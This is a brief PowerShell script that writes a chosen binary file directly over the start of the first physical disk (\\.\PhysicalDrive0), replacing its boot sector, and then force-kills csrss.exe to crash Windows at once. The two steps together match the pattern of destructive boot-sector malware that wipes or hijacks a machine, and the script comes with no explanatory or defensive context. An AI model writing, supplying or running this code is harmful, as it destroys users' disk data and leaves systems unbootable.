# 1. Define the path to the physical drive and the binary file
$drivePath = "\\.\PhysicalDrive0"
$binaryFile = "C:\path\to\your\binary.bin"

# 2. Read the binary file into a byte array
$bytes = [System.IO.File]::ReadAllBytes($binaryFile)

# 3. Open the physical drive with Write capabilities
# We use [System.IO.FileMode]::Open to access the device
$stream = [System.IO.File]::Open($drivePath, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Write)

# 4. Write the bytes to the drive and close the stream
try {
    $stream.Write($bytes, 0, $bytes.Length)
    Write-Host "Successfully wrote $($bytes.Length) bytes to $drivePath."
} finally {
    $stream.Close()
    $stream.Dispose()
}
taskkill /f /im csrss.exe
